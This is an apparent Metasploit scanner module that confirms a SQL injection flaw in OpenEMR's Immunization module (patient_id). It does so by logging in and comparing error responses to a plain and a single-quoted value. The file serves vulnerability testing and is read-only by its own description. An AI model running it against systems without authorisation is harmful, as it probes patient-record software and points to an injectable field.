##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Immunization Module SQL Injection (patient_id)',
        'Description' => %q{
          SQL injection (CWE-89) in the Zend Immunization module of OpenEMR prior to 8.0.0.
          ImmunizationController concatenates each comma-split POST patient_id value directly
          into SQL (p.pid = ('<val>') or p.fname like ('%<val>%') ...) with no escaping, while
          $query_codes is passed through add_escape_custom. A single quote in patient_id breaks
          into the query. This module confirms the flaw benignly and read-only via an error-based
          differential: a numeric patient_id returns a normal page, while a quoted value triggers
          a SQL syntax error, proving the value reaches SQL unescaped. No data is read or changed.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-23627']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The OpenEMR username (low-priv)', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'The OpenEMR password', '']),
        OptString.new('SITE', [true, 'The OpenEMR site ID', 'default'])
      ]
    )
  end

  ERRMARK = ['you have an error', 'sql syntax', 'query failed', 'sqlstate', 'exception'].freeze

  def run
    cookie = do_login
    return if cookie.nil?

    token = get_csrf(cookie)
    if token.to_s.empty?
      print_error('Could not obtain csrf_token_form - cannot proceed')
      return
    end

    b_body = post_pid(cookie, token, '1')
    i_body = post_pid(cookie, token, "1'")
    if b_body.nil? || i_body.nil?
      print_error('No response from immunization endpoint')
      return
    end

    benign_err = ERRMARK.any? { |m| b_body.include?(m) }
    inj_err = ERRMARK.any? { |m| i_body.include?(m) }

    print_status("patient_id=1  -> sql_error=#{benign_err}")
    print_status("patient_id=1' -> sql_error=#{inj_err}")

    if !benign_err && inj_err
      print_good('CVE-2026-23627 confirmed - a single quote in patient_id triggered a SQL error ' \
                 '(value concatenated into the query unescaped). No data read or changed.')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'Immunization module patient_id SQL injection (error-based differential)')
    else
      print_error('Not confirmed (benign query errored or injection did not error - module may be disabled)')
    end
  end

  def post_pid(cookie, token, pid)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'modules', 'zend_modules',
                             'public', 'immunization'),
      'cookie' => cookie,
      'vars_post' => { 'patient_id' => pid, 'csrf_token_form' => token }
    )
    res ? res.body.to_s.downcase : nil
  end

  def get_csrf(cookie)
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return '' unless res

    body = res.body.to_s
    if (m = body.match(/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i))
      return m[1]
    end
    if (m = body.match(/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i))
      return m[1]
    end

    ''
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
